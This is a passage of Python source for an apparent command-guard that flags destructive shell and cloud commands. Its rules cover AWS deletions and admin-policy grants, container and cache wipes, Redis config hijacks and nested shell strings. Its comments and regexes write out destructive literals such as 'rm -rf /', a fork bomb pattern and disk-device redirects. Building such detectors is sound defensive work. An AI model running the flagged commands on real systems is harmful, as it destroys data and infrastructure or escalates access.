            ["iotanalytics", "delete-dataset"],
            ["iotanalytics", "delete-channel"],
            ["iotanalytics", "delete-datastore"],
            ["iotsitewise", "delete-asset"],
            ["iotsitewise", "delete-project"],
            ["personalize", "delete-campaign"]):
        hits.append("infra_destroy")
    # IoT, FleetWise, Greengrass, Timestream,
    # Entity Resolution, DataZone, ARC zonal shift,
    # and B2B Data Interchange remnants: the IoT
    # billing group or job template the fleet runs
    # on, the FleetWise fleet or campaign collecting
    # vehicle data, the Greengrass component deployed
    # to edge devices, the Timestream scheduled query
    # materializing reports, the Entity Resolution
    # workflow or schema mapping matching records,
    # the DataZone project holding governed assets,
    # the zonal autoshift configuration protecting a
    # load balancer, and the B2BI transformer or
    # profile trading partners depend on. Deleting
    # the container drops the configured service other
    # clients depend on, with no undo on the far side.
    # Scoped forms stay allowed: one IoT certificate,
    # one FleetWise vehicle, read forms, dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["iot", "delete-billing-group"],
            ["iot", "delete-job-template"],
            ["iotfleetwise", "delete-fleet"],
            ["iotfleetwise", "delete-campaign"],
            ["greengrassv2", "delete-component"],
            ["timestream-query", "delete-scheduled-query"],
            ["entityresolution", "delete-matching-workflow"],
            ["entityresolution", "delete-schema-mapping"],
            ["datazone", "delete-project"],
            ["arc-zonal-shift",
             "delete-practice-run-configuration"],
            ["b2bi", "delete-transformer"],
            ["b2bi", "delete-profile"]):
        hits.append("infra_destroy")
    # Signer, Route 53 Resolver, IoT security,
    # Greengrass, Entity Resolution, and B2B Data
    # Interchange remnants: the signing profile
    # releases are signed with, the resolver endpoint
    # hybrid DNS depends on, the IoT authorizer,
    # Device Defender dimension, mitigation action,
    # or scheduled audit guarding the fleet, the
    # Greengrass deployment pushed to edge devices,
    # the ID mapping workflow joining identity
    # records, and the B2BI partnership trading
    # partners exchange through. Deleting the
    # container drops the configured service other
    # clients depend on, with no undo on the far
    # side. Scoped forms stay allowed: read forms
    # and dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["signer", "revoke-signing-profile"],
            ["route53resolver",
             "delete-resolver-endpoint"],
            ["iot", "delete-authorizer"],
            ["iot", "delete-dimension"],
            ["iot", "delete-mitigation-action"],
            ["iot", "delete-scheduled-audit"],
            ["greengrassv2", "delete-deployment"],
            ["entityresolution",
             "delete-id-mapping-workflow"],
            ["b2bi", "delete-partnership"]):
        hits.append("infra_destroy")
    # Billing and cost-management remnants: the
    # billing group charges are grouped by, the
    # budget alerting on spend, the cost anomaly
    # monitor and subscription watching for spikes,
    # the cost and usage report definition finance
    # reads, the invoice unit invoices are issued
    # to, the billing data export feeding reporting,
    # and the purchase order procurement tracks
    # against. Deleting the container drops the
    # configured billing guardrail other clients
    # depend on, with no undo on the far side.
    # Scoped forms stay allowed: read forms and
    # dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["billingconductor",
             "delete-billing-group"],
            ["budgets", "delete-budget"],
            ["ce", "delete-anomaly-monitor"],
            ["ce", "delete-anomaly-subscription"],
            ["cur", "delete-report-definition"],
            ["invoicing", "delete-invoice-unit"],
            ["bcm-data-exports", "delete-export"]):
        hits.append("infra_destroy")
    # Cost-category and pricing-calculator remnants:
    # the cost category definition expenses are
    # categorized by, and the saved bill estimate,
    # bill scenario, and workload estimate finance
    # modeled spend in. Deleting the definition
    # stops categorization from this month forward;
    # deleting a saved estimate drops the modeled
    # numbers other clients read, with no undo on
    # the far side. Scoped forms stay allowed: read
    # forms and dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["ce", "delete-cost-category-definition"],
            ["bcm-pricing-calculator",
             "delete-bill-estimate"],
            ["bcm-pricing-calculator",
             "delete-bill-scenario"],
            ["bcm-pricing-calculator",
             "delete-workload-estimate"]):
        hits.append("infra_destroy")
    # Tax, billing-view, and pricing remnants: the
    # tax registration invoices are issued under,
    # the billing view cost access is scoped by
    # (force deletion breaks derived views and
    # budgets), the Billing Conductor pricing plan,
    # pricing rule, and custom line item pro forma
    # bills are computed from, and the Partner
    # Central resource snapshot job. Deleting any
    # of them drops configuration other clients
    # read, with no undo on the far side. Scoped
    # forms stay allowed: read forms, stopping a
    # snapshot job, and dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["taxsettings",
             "delete-tax-registration"],
            ["taxsettings",
             "batch-delete-tax-registration"],
            ["taxsettings",
             "delete-supplemental-tax-registration"],
            ["billing", "delete-billing-view"],
            ["billingconductor",
             "delete-custom-line-item"],
            ["billingconductor",
             "delete-pricing-plan"],
            ["billingconductor",
             "delete-pricing-rule"],
            ["partnercentral-selling",
             "delete-resource-snapshot-job"]):
        hits.append("infra_destroy")
    # Billing guardrail remnants: the budget
    # notification (deleting it also deletes its
    # subscribers) and budget action that warn on
    # or act against overspend, the procurement
    # portal preference e-invoices are delivered
    # through, the account alternate contact for
    # billing, operations, or security, and the
    # resource policy sharing a Marketplace entity
    # or billing view. Deleting any of them
    # silently removes a guardrail or sharing
    # configuration other clients read, with no
    # undo on the far side. Scoped forms stay
    # allowed: deleting one budget subscriber,
    # read forms, and dry runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["budgets", "delete-notification"],
            ["budgets", "delete-budget-action"],
            ["invoicing",
             "delete-procurement-portal-preference"],
            ["account", "delete-alternate-contact"],
            ["marketplace-catalog",
             "delete-resource-policy"]):
        hits.append("infra_destroy")
    # Account identity remnants: disabling a
    # Region removes all IAM access to resources
    # in it and destroys IAM resources there,
    # starting or accepting a primary email
    # update changes the root user email the
    # account is recovered through, and
    # disassociating a private pricing contract
    # drops the negotiated rates the account is
    # billed under. None has an undo on the far
    # side. Scoped and reversible forms stay
    # allowed: enabling a Region, associating a
    # contract, opting out of Cost Optimization
    # Hub recommendations, read forms, and dry
    # runs.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["account", "disable-region"],
            ["account",
             "start-primary-email-update"],
            ["account",
             "accept-primary-email-update"],
            ["billing", "disassociate-contract"]):
        hits.append("infra_destroy")
    # Organization and identity remnants:
    # deregistering a delegated administrator or
    # disabling trusted access severs a security
    # service integration for every member
    # account at once, deleting the Identity
    # Center ABAC configuration deletes all of
    # its attribute mappings, and overwriting
    # primary or alternate contact information
    # redirects account recovery and billing
    # notices. None has an undo on the far side.
    # Enabling trusted access, registering a
    # delegated administrator, creating the ABAC
    # configuration, read forms, and dry runs
    # stay allowed.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["organizations",
             "deregister-delegated-administrator"],
            ["organizations",
             "disable-aws-service-access"],
            ["sso-admin",
             "delete-instance-access-control-"
             "attribute-configuration"],
            ["account", "put-contact-information"],
            ["account", "put-alternate-contact"]):
        hits.append("infra_destroy")
    # Organization policy and Identity Center
    # remnants: detaching or deleting an
    # organization policy, disabling a policy
    # type, or deleting the organization
    # resource policy removes a guardrail from
    # every account under the target at once,
    # and deleting a permission set, an
    # Identity Center application, or a trusted
    # token issuer destroys the access path
    # built on it. None has an undo on the far
    # side. Attaching a policy, enabling a
    # policy type, creating a permission set
    # or token issuer, deleting one scoped
    # account assignment (ordinary offboarding,
    # reversible by recreating it), read forms,
    # and dry runs stay allowed. There is no
    # update-organization command and no
    # feature-set downgrade to block: enabling
    # all features is one-way.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["organizations", "delete-policy"],
            ["organizations", "detach-policy"],
            ["organizations", "disable-policy-type"],
            ["organizations",
             "delete-resource-policy"],
            ["sso-admin", "delete-permission-set"],
            ["sso-admin", "delete-application"],
            ["sso-admin",
             "delete-trusted-token-issuer"]):
        hits.append("infra_destroy")
    # Permission-set and application policy
    # stripping: deleting a permission set's
    # inline policy or permissions boundary,
    # or detaching a managed or customer
    # managed policy from it, rewrites access
    # for every principal and account
    # provisioned from that set at once, and
    # detaching a deny policy or dropping the
    # boundary expands access instead of
    # removing it. Deleting an application's
    # authentication method, access scope, or
    # grant breaks the sign-in path built on
    # it the same way. None has an undo on
    # the far side. Attaching or putting a
    # policy or boundary, provisioning,
    # deleting one scoped application
    # assignment or group membership
    # (ordinary offboarding, reversible by
    # recreating it), read forms, and dry
    # runs stay allowed.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["sso-admin",
             "delete-inline-policy-"
             "from-permission-set"],
            ["sso-admin",
             "delete-permissions-boundary-"
             "from-permission-set"],
            ["sso-admin",
             "detach-managed-policy-"
             "from-permission-set"],
            ["sso-admin",
             "detach-customer-managed-policy-"
             "reference-from-permission-set"],
            ["sso-admin",
             "delete-application-"
             "authentication-method"],
            ["sso-admin",
             "delete-application-access-scope"],
            ["sso-admin",
             "delete-application-grant"]):
        hits.append("infra_destroy")
    # IAM policy stripping: detaching a
    # managed policy or deleting an inline
    # policy from a role or group rewrites
    # access for every principal or workload
    # behind it at once, and
    # detaching a deny policy or deleting a
    # permissions boundary expands access
    # instead of removing it. Deleting the
    # account password policy drops the
    # password rules for every IAM user in
    # the account. None has an undo on the
    # far side. Attaching or putting a
    # policy or boundary, deleting one
    # scoped policy version, account alias,
    # group membership, or one user's policy
    # (single identity, like deleting one
    # access key), read forms, and
    # dry runs stay allowed.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["iam", "detach-role-policy"],
            ["iam", "delete-role-policy"],
            ["iam", "detach-group-policy"],
            ["iam", "delete-group-policy"],
            ["iam",
             "delete-role-permissions-boundary"],
            ["iam",
             "delete-user-permissions-boundary"],
            ["iam",
             "delete-account-password-policy"]):
        hits.append("infra_destroy")
    # IAM authentication and instance-profile
    # destruction: deleting a login profile
    # destroys the console password with no
    # undo, deactivating or deleting an MFA
    # device strips the second factor, and
    # removing a role from an instance
    # profile or deleting the profile cuts
    # every EC2 workload using it off from
    # its credentials at once. Creating a
    # login profile, enabling MFA, adding a
    # role to a profile, deleting one scoped
    # credential (access key, service-specific
    # credential, server or signing
    # certificate, SSH key), read forms, and
    # dry runs stay allowed.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["iam", "delete-login-profile"],
            ["iam", "deactivate-mfa-device"],
            ["iam", "delete-virtual-mfa-device"],
            ["iam", "delete-instance-profile"],
            ["iam",
             "remove-role-from-instance-profile"]):
        hits.append("infra_destroy")
    # IAM federation and trust rewriting:
    # removing an OIDC client ID, replacing
    # provider thumbprints or SAML metadata,
    # or deleting a workload identity
    # provider, its outbound signer, or its
    # resource policy breaks or repoints
    # federated sign-in for every workload
    # behind it; rewriting a role trust
    # policy changes who may assume the role,
    # and updating another user's login
    # profile resets their console password.
    # Adding a client ID, creating a
    # provider, changing your own password,
    # scoped policy-version and password
    # policy updates, renames, read forms,
    # and dry runs stay allowed.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["iam",
             "remove-client-id-from-"
             "open-id-connect-provider"],
            ["iam",
             "delete-workload-identity-provider"],
            ["iam",
             "delete-workload-identity-"
             "provider-outbound-signer"],
            ["iam",
             "delete-workload-identity-"
             "provider-resource-policy"],
            ["iam",
             "update-open-id-connect-"
             "provider-thumbprint"],
            ["iam", "update-saml-provider"],
            ["iam", "update-assume-role-policy"],
            ["iam", "update-login-profile"]):
        hits.append("infra_destroy")
    # IAM privilege granting, scoped by
    # decision: granting is escalation but
    # also ordinary, reversible work, and
    # txguard is a flight recorder, not a
    # firewall, so scoped grants stay
    # allowed and journaled (ReadOnlyAccess
    # or a custom policy attach, group
    # membership, creating an access key,
    # an opaque file:// policy document
    # whose contents cannot be verified
    # from the command line). Only the
    # unambiguous full-admin forms trip:
    # attaching AdministratorAccess or
    # IAMFullAccess (full IAM is a direct
    # path to admin) to a role, user,
    # group, or permission set, and an
    # inline or default policy version
    # whose literal document grants every
    # action on every resource.
    if cmd == "aws" and not dry_run:
        admin_policy = any(
            a.rsplit("/", 1)[-1] in (
                "AdministratorAccess",
                "IAMFullAccess") for a in sub)
        joined = " ".join(sub)
        admin_document = bool(
            re.search(
                r'Action"?\s*:\s*\[?\s*"?(\*|\*:\*)"',
                joined)
            and re.search(
                r'Resource"?\s*:\s*\[?\s*"\*"',
                joined))
        if admin_policy and sub[:2] in (
                ["iam", "attach-role-policy"],
                ["iam", "attach-user-policy"],
                ["iam", "attach-group-policy"],
                ["sso-admin",
                 "attach-managed-policy-"
                 "to-permission-set"]):
            hits.append("infra_destroy")
        if admin_document and (
                sub[:2] in (
                    ["iam", "put-role-policy"],
                    ["iam", "put-user-policy"],
                    ["iam", "put-group-policy"],
                    ["sso-admin",
                     "put-inline-policy-"
                     "to-permission-set"])
                or (sub[:2] == [
                        "iam",
                        "create-policy-version"]
                    and "--set-as-default" in sub)):
            hits.append("infra_destroy")
    if cmd in ("docker", "podman", "nerdctl", "finch") and (
            sub[:2] == ["volume", "prune"]
            or (sub[:2] == ["system", "prune"]
                and "--volumes" in sub)):
        hits.append("infra_destroy")
    # Podman system prune --all/-a recursively removes all
    # unused pods, containers, images, networks, and volume
    # data, unlike the docker/nerdctl --all form, which
    # never touches volumes and stays allowed. Buildah
    # prune --all/-a removes every local image without a
    # container, like the rmi --all form below; plain
    # buildah prune (intermediate images and cache) and
    # rmi --prune (untagged dangling only) stay allowed.
    if cmd == "podman" and sub[:2] == ["system", "prune"] \
            and any(a == "--all" or (
                a.startswith("-") and not a.startswith("--")
                and "a" in a[1:]) for a in sub[2:]):
        hits.append("infra_destroy")
    if cmd == "buildah" and sub[:1] == ["prune"] and any(
            a == "--all" or (
                a.startswith("-") and not a.startswith("--")
                and "a" in a[1:]) for a in sub[1:]):
        hits.append("infra_destroy")
    # Finch system prune cleans unused volumes by default,
    # no --volumes opt-in needed, so the plain form counts.
    if cmd == "finch" and sub[:2] == ["system", "prune"]:
        hits.append("infra_destroy")
    # Removing the Finch VM deletes its disk image and every
    # container and volume inside it, like colima delete.
    # Stopping the VM stays allowed.
    if cmd == "finch" and sub[:2] == ["vm", "remove"]:
        hits.append("infra_destroy")
    # Whole local container store: podman system reset removes
    # every pod, container, image, network, volume, and the
    # storage directories themselves. Removing every image at
    # once (rmi --all) takes locally built, unpushed images
    # with it. Image/container prune without volumes stays
    # allowed, like docker system prune -f: it only removes
    # unused, rebuildable objects and never volume data.
    if cmd == "podman" and sub[:2] == ["system", "reset"]:
        hits.append("infra_destroy")
    if cmd in ("podman", "buildah") and (
            sub[:1] == ["rmi"]
            or sub[:2] in (["image", "rm"], ["image", "remove"])
            ) and any(
                a == "--all" or (a.startswith("-")
                                 and not a.startswith("--")
                                 and "a" in a[1:])
                for a in sub):
        hits.append("infra_destroy")
    # Removing every container at once takes each writable
    # layer with it, running ones too under -f. One named
    # container stays allowed, as does listing with -a.
    # crictl is the node runtime: rm/rmp --all clears every
    # container or pod sandbox on the node.
    if cmd in ("podman", "buildah") and (
            sub[:1] == ["rm"]
            or sub[:2] in (["container", "rm"],
                           ["container", "remove"])
            ) and any(
                a == "--all" or (a.startswith("-")
                                 and not a.startswith("--")
                                 and "a" in a[1:])
                for a in sub):
        hits.append("infra_destroy")
    if cmd == "crictl" and sub[:1] in (["rm"], ["rmp"]) and any(
            a == "--all" or (a.startswith("-")
                             and not a.startswith("--")
                             and "a" in a[1:])
            for a in sub):
        hits.append("infra_destroy")
    # The pod and secret siblings of the container/image
    # rm --all forms above: pod rm --all/-a removes every
    # pod and its containers (running ones too under -f),
    # and secret rm --all/-a removes every stored secret.
    # One named pod or secret and listing with -a stay
    # allowed. Network rm has no --all form.
    if cmd == "podman" and sub[:2] in (
            ["pod", "rm"], ["pod", "remove"],
            ["secret", "rm"], ["secret", "remove"]) and any(
            a == "--all" or (a.startswith("-")
                             and not a.startswith("--")
                             and "a" in a[1:])
            for a in sub[2:]):
        hits.append("infra_destroy")
    # The remaining all-form siblings of the store deletes
    # above: crictl rmi --all/-a removes every image on the
    # node (the --prune form only takes unused images and
    # stays allowed, as does one named image), docker
    # buildx rm --all-inactive removes every inactive
    # builder with its local cache (one named builder and
    # ls stay allowed; buildx rm has no --all form), and
    # podman network rm --force/-f stops and removes every
    # container using the named network (a plain named
    # network rm and ls stay allowed).
    if cmd == "crictl" and sub[:1] == ["rmi"] and any(
            a == "--all" or (a.startswith("-")
                             and not a.startswith("--")
                             and "a" in a[1:])
            for a in sub[1:]):
        hits.append("infra_destroy")
    if cmd == "docker" and sub[:2] == ["buildx", "rm"] and any(
            a in ("--all-inactive", "--all-inactive=true",
                  "--all-inactive=True")
            for a in sub[2:]):
        hits.append("infra_destroy")
    if cmd == "podman" and sub[:2] in (
            ["network", "rm"], ["network", "remove"]) and any(
            a == "--force" or (a.startswith("-")
                               and not a.startswith("--")
                               and "f" in a[1:])
            for a in sub[2:]):
        hits.append("infra_destroy")
    # s5cmd rm with a bucket-root wildcard deletes every
    # object in the bucket through the batch API. One
    # named object, a prefix wildcard below the root, ls,
    # and --dry-run stay allowed.
    if cmd == "s5cmd" and not dry_run and sub[:1] == ["rm"] \
            and any(re.fullmatch(r"s3://[^/]+/\*", t)
                    or t == "s3://*"
                    for t in _targets(sub[1:])):
        hits.append("infra_destroy")
    # targetcli clearconfig confirm=true clears the entire
    # local iSCSI target configuration. Without the
    # confirm parameter it refuses and stays allowed, as
    # do saveconfig and ls.
    if cmd == "targetcli" and sub[:1] == ["clearconfig"] and any(
            a.lower() == "confirm=true" for a in sub[1:]):
        hits.append("infra_destroy")
    # memcached-tool flush_all empties the whole cache,
    # like the redis FLUSHALL form below; stats and
    # display reads stay allowed.
    if cmd == "memcached-tool" and "flush_all" in args:
        hits.append("infra_destroy")
    if cmd == "dropdb" and _targets(args):
        hits.append("infra_destroy")
    # pg_dropcluster removes the whole Debian Postgres
    # cluster, data directory included, like dropdb for
    # every database in it at once. pg_lsclusters and
    # pg_ctlcluster start/stop stay allowed.
    if cmd == "pg_dropcluster" and _targets(args):
        hits.append("infra_destroy")
    # Cache wipes: FLUSHALL/FLUSHDB on redis-cli and its
    # protocol-compatible forks (valkey-cli, keydb-cli), the
    # same flush inside an EVAL script or a herestring, and
    # SHUTDOWN NOSAVE (stops the server discarding unsaved
    # data; SHUTDOWN SAVE persists first and stays allowed,
    # as do reads, one-key DEL, and a key named flushall).
    # memflush exists only to flush a memcached server.
    _cache_verb = None
    _cache_rest = []
    if cmd in ("redis-cli", "valkey-cli", "keydb-cli"):
        _i = 0
        while _i < len(args):
            _a = args[_i]
            if _a in ("-h", "-p", "-a", "-n", "-u", "-s",
                      "--user", "--pass", "--cacert", "--cert",
                      "--key", "--sni", "-r", "-i", "--cluster",
                      "--function-rdb", "--lru-test"):
                _i += 2
                continue
            if _a.startswith("-"):
                _i += 1
                continue
            _cache_verb = _a.lower()
            _cache_rest = [a.lower() for a in args[_i + 1:]]
            break
    # DEBUG SEGFAULT/PANIC crashes the server outright, and
    # CONFIG SET on dir/dbfilename hijacks where the next
    # BGSAVE writes (the classic dump-to-cron path), while
    # an empty requirepass or save value strips auth or
    # persistence and protected-mode no drops the loopback
    # guard. DEBUG OBJECT, CONFIG GET/REWRITE, tuning sets
    # (maxmemory, appendonly), and setting a password or a
    # save schedule stay allowed.
    if cmd in ("redis-cli", "valkey-cli", "keydb-cli") and (
            (_cache_verb == "debug" and _cache_rest[:1] in
             (["segfault"], ["panic"]))
            or (_cache_verb == "config" and (
                _cache_rest[:2] in (["set", "dir"],
                                    ["set", "dbfilename"])
                # An empty-string value normalizes away, so
                # the value-less form is the stripped-auth /
                # stripped-persistence spelling.
                or _cache_rest in (["set", "requirepass"],
                                   ["set", "save"])
                or _cache_rest[:3] ==
                ["set", "protected-mode", "no"]))
            or ("<<<" in stage and re.search(
                r"\bdebug\s+(?:segfault|panic)\b"
                r"|\bconfig\s+set\s+(?:dir|dbfilename)\b",
                stage, re.I))):
        hits.append("infra_destroy")
    # ACL SETUSER with a nopass, all-keys, or all-commands
    # grant (or the dangerous/admin categories) hands out an
    # unauthenticated or unrestricted login, FUNCTION FLUSH
    # deletes every loaded library at once, FUNCTION LOAD
    # REPLACE overwrites an existing library's code, and
    # MODULE LOAD runs native code inside the server
    # process. Scoped provisioning (one user, a key pattern,
    # named commands), ACL reads, one FUNCTION DELETE or
    # DELUSER, SCRIPT FLUSH (cache only), and MODULE LIST
    # stay allowed.
    _acl_grants = {"nopass", "allkeys", "allcommands",
                   "+@all", "+@dangerous", "+@admin", "~*"}
    if cmd in ("redis-cli", "valkey-cli", "keydb-cli") and (
            (_cache_verb == "acl"
             and _cache_rest[:1] == ["setuser"]
             and any(t in _acl_grants for t in _cache_rest[1:]))
            or (_cache_verb == "function"
                and (_cache_rest[:1] == ["flush"]
                     or _cache_rest[:2] == ["load", "replace"]))
            or (_cache_verb == "module"
                and _cache_rest[:1] == ["load"])
            or ("<<<" in stage and re.search(
                r"\bacl\s+setuser\b[^|]*"
                r"(?:nopass|allkeys|allcommands"
                r"|\+@(?:all|dangerous|admin)|~\*)"
                r"|\bfunction\s+(?:flush|load\s+replace)\b"
                r"|\bmodule\s+load\b",
                stage, re.I))):
        hits.append("infra_destroy")
    if cmd in ("redis-cli", "valkey-cli", "keydb-cli") and (
            _cache_verb in ("flushall", "flushdb")
            or re.search(
                r"redis\.call\s*\(\s*['\"]flush(?:all|db)['\"]",
                stage, re.I)
            or ("<<<" in stage and re.search(
                r"\bflush(?:all|db)\b", stage, re.I))
            or any(a.lower() == "shutdown"
                   and i + 1 < len(args)
                   and args[i + 1].lower() == "nosave"
                   for i, a in enumerate(args))):
        hits.append("infra_destroy")
    if cmd == "memflush":
        hits.append("infra_destroy")
    if cmd in ("mongo", "mongosh") and _MONGO_WIPE_RE.search(stage):
        hits.append("infra_destroy")
    if cmd in ("curl", "wget", "http", "https", "curlie") \
            and _http_db_wipe(cmd, args, stage):
        hits.append("infra_destroy")
    # arangosh is the same JS-eval shape as mongosh: the
    # database and collection drops live in the eval string,
    # not a subcommand. Reads (count, _collections) stay
    # allowed.
    if cmd == "arangosh" and any(
            marker in stage for marker in
            ("_dropDatabase", "._drop(", ".truncate()")):
        hits.append("infra_destroy")
    # cypher-shell carries the statement in the eval string
    # like mongosh: DROP DATABASE and CREATE OR REPLACE
    # DATABASE (equivalent to drop plus create upstream)
    # destroy the database, and an unfiltered MATCH ...
    # DELETE wipes every matched node. A property map or
    # WHERE scopes the delete to named rows and stays
    # allowed, as do DROP INDEX (rebuildable) and reads.
    if cmd == "cypher-shell" and (
            re.search(r"\bdrop\s+database\b", stage, re.I)
            or re.search(
                r"\bcreate\s+or\s+replace\s+"
                r"(composite\s+)?database\b", stage, re.I)
            or (re.search(r"\bmatch\b.*\b(detach\s+)?delete\b",
                          stage, re.I | re.S)
                and "{" not in stage
                and not re.search(r"\bwhere\b", stage, re.I))):
        hits.append("infra_destroy")
    # nodetool truncate empties a table cluster-wide, the
    # same wipe cqlsh TRUNCATE already trips. Node removal
    # takes a cluster member out for good (assassinate
    # without re-replicating), and
    # clearsnapshot with no -t tag removes every snapshot
    # on the node, the backup safety net included. One
    # named snapshot, removenode status, repair, and
    # status reads stay allowed. Global connection flags
    # (-h/-p/-u/-pw and long forms) precede the verb.
    if cmd == "nodetool":
        verb_at = None
        i = 0
        while i < len(args):
            a = args[i]
            if a in ("-h", "--host", "-p", "--port", "-u",
                     "--username", "-pw", "--password",
                     "-pwf", "--password-file"):
                i += 2
                continue
            if a.startswith("-"):
                i += 1
                continue
            verb_at = i
            break
        if verb_at is not None:
            verb, rest = args[verb_at], args[verb_at + 1:]
            if verb in ("decommission", "assassinate",
                        "truncate"):
                hits.append("infra_destroy")
            elif verb == "removenode" and rest \
                    and rest[0] != "status":
                hits.append("infra_destroy")
            elif verb == "clearsnapshot" and not any(
                    a in ("-t", "--tag")
                    or a.startswith("--tag=") for a in rest):
                hits.append("infra_destroy")
    # Overwriting a system file without a redirect: cp/mv/install/
    # ln onto it, tee into it, dd of= it, sed -i on it. The last
    # non-flag argument is the destination for the copy family
    # (install's -m/-o/-g values are not); -t names it directly.
    if cmd in ("cp", "mv", "install", "ln", "tee"):
        dests: list[str] = []
        if cmd == "tee":
            dests = _targets(args)
        else:
            rest = list(args)
            value_flags = {"-t", "--target-directory", "-S",
                           "--suffix", "-m", "--mode", "-o",
                           "--owner", "-g", "--group"}
            positional: list[str] = []
            while rest:
                arg = rest.pop(0)
                if arg in ("-t", "--target-directory") and rest:
                    dests.append(rest.pop(0))
                elif arg.startswith("--target-directory="):
                    dests.append(arg.split("=", 1)[1])
                elif arg in value_flags and rest:
                    rest.pop(0)
                elif not arg.startswith("-"):
                    positional.append(arg)
            # `ln -s /etc/passwd` alone links into the cwd; the
            # destination exists only with a second positional.
            if not dests and len(positional) >= 2:
                dests = [positional[-1]]
        if any(_is_system_path(d) for d in dests):
            hits.append("overwrite_system_file")
    if cmd == "dd":
        for arg in args:
            if arg.startswith("of=") and _is_system_path(arg[3:]):
                hits.append("overwrite_system_file")
    if cmd == "sed" and ("i" in short or
                         any(a.startswith("in-place") for a in longs)) \
            and any(_is_system_path(t) for t in _targets(args)):
        hits.append("overwrite_system_file")

    # Here-string into a shell or scheduler runs the literal:
    # bash <<< 'rm -rf /', at now<<<'rm -rf /', and a crontab
    # line's schedule strips before judging.
    if depth < 3 and (cmd in _SHELLS
                      or cmd in ("at", "batch", "crontab")):
        inner = _herestring_arg(args)
        if cmd == "crontab":
            inner = _cron_inner(inner)
        if inner:
            hits.extend(shell_denylist_hits(inner, depth + 1))
    # Nested command strings: bash -c '...', eval ..., sh -c "..."
    if depth < 3 and cmd in _SHELLS and "-c" in args:
        inner = " ".join(args[args.index("-c") + 1:])
        hits.extend(shell_denylist_hits(inner, depth + 1))
    if depth < 3 and cmd == "eval" and args:
        hits.extend(shell_denylist_hits(" ".join(args), depth + 1))
    # Windows shells carry the command the same way:
    # cmd /c '...', cmd /k '...', powershell -Command '...',
    # pwsh -c '...'. A script file (powershell -File x.ps1)
    # carries no literal and is not judged here.
    if depth < 3:
        win = _windows_command(cmd)
        low = [a.lower() for a in args]
        inner = ""
        if win == "cmd":
            for flag in ("/c", "/k"):
                if flag in low:
                    inner = " ".join(
                        args[low.index(flag) + 1:])
                    break
        elif win in ("powershell", "pwsh"):
            for i, a in enumerate(low):
                if a in ("-command", "-c") or (
                        len(a) >= 3
                        and "-command".startswith(a)):
                    inner = " ".join(args[i + 1:])
                    break
        if inner:
            hits.extend(shell_denylist_hits(inner, depth + 1))
    # Nested-string wrappers: su/runuser/flock/capsh/script/sg
    # -c 'cmd' (clusters included), env -S 'cmd'.
    if depth < 3:
        inner = _nested_command_string(cmd, args)
        if inner:
            hits.extend(shell_denylist_hits(inner, depth + 1))
    # ssh host 'cmd' runs the trailing words on the remote shell.
    # Dokku's documented remote form, ssh -t dokku@host
    # apps:destroy <app> (the --force flag rides after --),
    # reaches the remote shell as a bare subcommand with no
    # dokku word, so when the login user is dokku (in the
    # host, -l, or -o User=) the remote words are analyzed
    # as a dokku invocation. Reads like apps:list and
    # config, and non-dokku hosts, stay allowed.
    if depth < 3 and cmd == "ssh":
        rest = list(args)
        ssh_value_flags = {"-b", "-c", "-D", "-E", "-e", "-F", "-I",
                           "-i", "-J", "-L", "-l", "-m", "-O", "-o",
                           "-p", "-Q", "-R", "-S", "-W", "-w"}
        login_user = ""
        while rest and rest[0].startswith("-") and rest[0] != "-":
            flag = rest.pop(0)
            if flag in ssh_value_flags and rest:
                value = rest.pop(0)
                if flag == "-l":
                    login_user = value
                elif flag == "-o" and value.lower().startswith(
                        "user="):
                    login_user = value[5:]
            elif flag.startswith("-l") and len(flag) > 2:
                login_user = flag[2:]
            elif flag.startswith("-o") and flag[2:].lower(
                    ).startswith("user="):
                login_user = flag[7:]
        if rest:
            host = rest[0]
            if "@" in host:
                login_user = host.split("@", 1)[0]
            remote = rest[1:]  # drop the host
            if remote and remote[0] == "--":
                remote = remote[1:]
            if remote:
                if login_user == "dokku":
                    remote = ["dokku"] + remote
                hits.extend(shell_denylist_hits(
                    " ".join(remote), depth + 1))
    # Interpreter one-liners that delete trees by API name, or a
    # single system file by path literal. php's code flag is -r.
    if cmd in _INTERPRETERS and (
            any(f in args for f in ("-c", "-e")) or
            (cmd == "php" and "-r" in args)):
        code = " ".join(args)
        if re.search(r"rmtree|rm_rf|rmSync|removedirs|"
                     r"FileUtils\.rm|shutil\.rmtree", code):
            hits.append("interpreter_recursive_delete")
        if re.search(
                r"(?:os\.remove|os\.unlink|\.unlinkSync|\.unlink|unlink|"
                r"File\.delete|remove)"
                r"\s*\(?\s*(?:glob\s*)?['\"]"
                r"(?:/(?:etc|boot|bin|sbin|usr)/|/\*?['\"])", stage):
            hits.append("interpreter_system_delete")
    # Command strings other tools run for the caller:
    # os.system('rm -rf /'), subprocess.run(['rm', '-rf', '/']),
    # perl/ruby/awk system("..."), sed '1e rm -rf /', vim -c
    # '!rm -rf /', tar --to-command='rm -rf /'. The literal is
    # analyzed as a command; a mere mention (print('rm -rf /'))
    # is not.
    if depth < 3:
        for inner in _carried_command_strings(cmd, args, stage):
            hits.extend(shell_denylist_hits(inner, depth + 1))
    return hits


def shell_denylist_hits(command: str, _depth: int = 0) -> list[str]:
    """Rule names a shell command trips, in first-hit order.

    Command-position matching after normalization (see module notes
    above): mentions inside echo/grep arguments do not fire, wrapped
    and spliced spellings do. An empty list means allowed."""
    if _depth > 3 or not command.strip():
        return []
    cmd = _normalize_shell(command)
    hits: list[str] = []

    def add(rule: str) -> None:
        if rule not in hits:
            hits.append(rule)

    # Fork bomb under any function name: f(){ f|f& };f
    if re.search(r"([\w:]+)\s*\(\s*\)\s*\{[^}]*\1\s*\|\s*\1", cmd):
        add("fork_bomb")
    # Redirect straight onto a block device or a system file.
    if re.search(r">\s*/dev/(sd|nvme|hd|vd|mmcblk|disk)", cmd):
        add("disk_wipe")
    if re.search(r"(?<![\d>])>>?\s*/(etc|boot|bin|sbin)/", cmd):
        add("redirect_system_file")

    # Alias and function bodies run when the name is later invoked
